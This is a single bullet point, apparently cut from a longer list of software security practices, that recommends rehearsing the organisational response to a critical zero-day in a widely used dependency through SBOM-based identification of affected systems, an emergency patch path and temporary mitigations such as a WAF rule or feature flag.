- **Incident response rehearsal for a supply-chain 0-day specifically** — given a critical vulnerability disclosed in a widely-used dependency (Log4Shell-style), test/rehearse the actual organizational response process: can affected systems be identified quickly (via the SBOM above), is there a fast, tested emergency patching/mitigation deployment path (distinct from normal release cadence, since a critical 0-day under active exploitation doesn't wait for the next scheduled release), and is there a temporary mitigation option (a WAF rule, a feature flag disabling the vulnerable code path) available while a proper patch is being tested and rolled out — treating this as a rehearsed incident-response capability, not something invented from scratch under pressure during the next real 0-day.